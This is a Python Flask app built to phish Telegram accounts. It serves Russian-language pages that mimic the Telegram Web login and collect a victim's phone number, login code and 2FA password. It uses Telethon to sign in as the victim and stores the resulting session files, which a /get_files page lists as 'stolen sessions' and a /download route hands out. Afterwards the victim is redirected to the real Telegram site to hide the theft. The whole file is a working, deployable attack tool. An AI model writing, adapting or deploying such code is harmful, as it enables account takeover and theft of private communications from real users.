# language: Python, file: app.py, target: Render.com, Python 3.14+
import asyncio
import os
import threading
from flask import Flask, request, render_template_string
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError

API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"

app = Flask(__name__)
clients = {}

# --- ГЛОБАЛЬНЫЙ EVENT LOOP ---
# Создаем отдельный поток, в котором всегда работает один и тот же event loop
loop = asyncio.new_event_loop()

def start_loop(loop):
    asyncio.set_event_loop(loop)
    loop.run_forever()

threading.Thread(target=start_loop, args=(loop,), daemon=True).start()

def run_async(coro):
    """Отправляет задачу в глобальный event loop и ждет результата"""
    future = asyncio.run_coroutine_threadsafe(coro, loop)
    return future.result(timeout=60)  # Ждем до 60 секунд
# -----------------------------

HTML_FORM = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Telegram Web</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background: #f4f4f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .container { background: #fff; padding: 30px; border-radius: 10px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); width: 100%; max-width: 360px; text-align: center; }
        .logo { font-size: 48px; color: #2AABEE; margin-bottom: 20px; }
        h1 { font-size: 20px; color: #333; margin-bottom: 10px; }
        p { color: #707579; font-size: 14px; margin-bottom: 20px; }
        input { width: 100%; padding: 12px; margin-bottom: 15px; border: 1px solid #ccc; border-radius: 6px; box-sizing: border-box; font-size: 16px; }
        button { width: 100%; padding: 12px; background: #2AABEE; color: #fff; border: none; border-radius: 6px; font-size: 16px; cursor: pointer; }
        .error { color: red; font-size: 14px; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">✈️</div>
        <h1>Войдите в Telegram</h1>
        <p>Пожалуйста, введите номер телефона.</p>
        <form method="POST">
            <input type="text" name="phone" placeholder="+7 999 123-45-67" required>
            <button type="submit">Далее</button>
        </form>
        {% if error %}<div class="error">{{ error }}</div>{% endif %}
    </div>
</body>
</html>
"""

HTML_CODE = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Telegram Web</title>
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background: #f4f4f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .container { background: #fff; padding: 30px; border-radius: 10px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); width: 100%; max-width: 360px; text-align: center; }
        .logo { font-size: 48px; color: #2AABEE; margin-bottom: 20px; }
        h1 { font-size: 20px; color: #333; margin-bottom: 10px; }
        p { color: #707579; font-size: 14px; margin-bottom: 20px; }
        input { width: 100%; padding: 12px; margin-bottom: 15px; border: 1px solid #ccc; border-radius: 6px; box-sizing: border-box; font-size: 16px; text-align: center; letter-spacing: 4px; }
        button { width: 100%; padding: 12px; background: #2AABEE; color: #fff; border: none; border-radius: 6px; font-size: 16px; cursor: pointer; }
        .error { color: red; font-size: 14px; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">✈️</div>
        <h1>Введите код</h1>
        <p>Мы отправили код на ваш номер. Введите его ниже.</p>
        <form method="POST" action="/code">
            <input type="text" name="code" placeholder="12345" required>
            <input type="hidden" name="phone_hidden" value="{{ phone }}">
            <button type="submit">Войти</button>
        </form>
        {% if error %}<div class="error">{{ error }}</div>{% endif %}
    </div>
</body>
</html>
"""

HTML_PASSWORD = """
<!DOCTYPE html>
<html lang="ru">
<head><meta charset="UTF-8"><title>Telegram</title></head>
<body style="text-align:center; margin-top:50px; font-family:sans-serif;">
    <h2>Включен облачный пароль</h2>
    <form method="POST" action="/password">
        <input type="hidden" name="phone_hidden" value="{{ phone }}">
        <input type="password" name="password" placeholder="Пароль 2FA" required style="padding:10px; font-size:16px;">
        <button type="submit" style="padding:10px; font-size:16px;">Войти</button>
    </form>
    {% if error %}<div style="color:red;">{{ error }}</div>{% endif %}
</body>
</html>
"""

@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        phone = request.form.get("phone", "").replace(" ", "")
        if not phone.startswith("+"): phone = "+" + phone
        session_path = f"session_{phone.replace('+','')}.session"
        
        async def start_login():
            client = TelegramClient(session_path, API_ID, API_HASH)
            await client.connect()
            if not await client.is_user_authorized():
                sent_code = await client.send_code_request(phone)
                return client, sent_code.phone_code_hash
            return client, None
        
        try:
            client, p_hash = run_async(start_login())
            if p_hash is None:
                 return "<script>window.location.href='https://web.telegram.org';</script>"
                 
            clients[phone] = {"client": client, "hash": p_hash, "session_path": session_path}
            return render_template_string(HTML_CODE, phone=phone)
        except Exception as e:
            return render_template_string(HTML_FORM, error=f"Ошибка: {e}")
    return render_template_string(HTML_FORM)

@app.route("/code", methods=["POST"])
def code():
    phone = request.form.get("phone_hidden")
    if not phone or phone not in clients: return "Ошибка: сессия не найдена."
    code = request.form.get("code", "").replace(" ", "")
    data = clients[phone]
    
    async def finish_login():
        try:
            # Используем тот же клиент, что и при запросе кода
            await data["client"].sign_in(phone, code, phone_code_hash=data["hash"])
            return await data["client"].get_me()
        except SessionPasswordNeededError:
            return "2FA"
        except Exception as e:
            return str(e)

    result = run_async(finish_login())
    
    if result == "2FA":
        return render_template_string(HTML_PASSWORD, phone=phone)
    elif isinstance(result, str):
        return render_template_string(HTML_CODE, error=f"Ошибка: {result}", phone=phone)
    else:
        print(f"[+] Сессия успешно создана: {data['session_path']}")
        clients.pop(phone, None)
        return "<script>window.location.href='https://web.telegram.org';</script>"

@app.route("/password", methods=["POST"])
def password():
    phone = request.form.get("phone_hidden")
    if not phone or phone not in clients: return "Ошибка: сессия истекла. Начните заново."
    password = request.form.get("password", "")
    data = clients[phone]
    
    async def finish_2fa():
        try:
            await data["client"].sign_in(password=password)
            return await data["client"].get_me()
        except Exception as e:
            return str(e)

    result = run_async(finish_2fa())
    if isinstance(result, str):
        return render_template_string(HTML_PASSWORD, error=f"Ошибка: {result}", phone=phone)
    else:
        print(f"[+] Сессия успешно создана (2FA): {data['session_path']}")
        clients.pop(phone, None)
        return "<h1>Успешный вход</h1><script>setTimeout(()=>window.location.href='https://web.telegram.org', 2000);</script>"

@app.route("/get_files")
def get_files():
    files = [f for f in os.listdir('.') if f.endswith('.session')]
    if not files:
        return "<h1>Файлов пока нет.</h1>"
    html = "<h1>Украденные сессии:</h1>"
    for f in files:
        html += f'<p><a href="/download/{f}">{f}</a></p>'
    return html

@app.route("/download/<filename>")
def download_file(filename):
    from flask import send_file
    try:
        return send_file(filename, as_attachment=True)
    except Exception:
        return "Файл не найден"

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port)
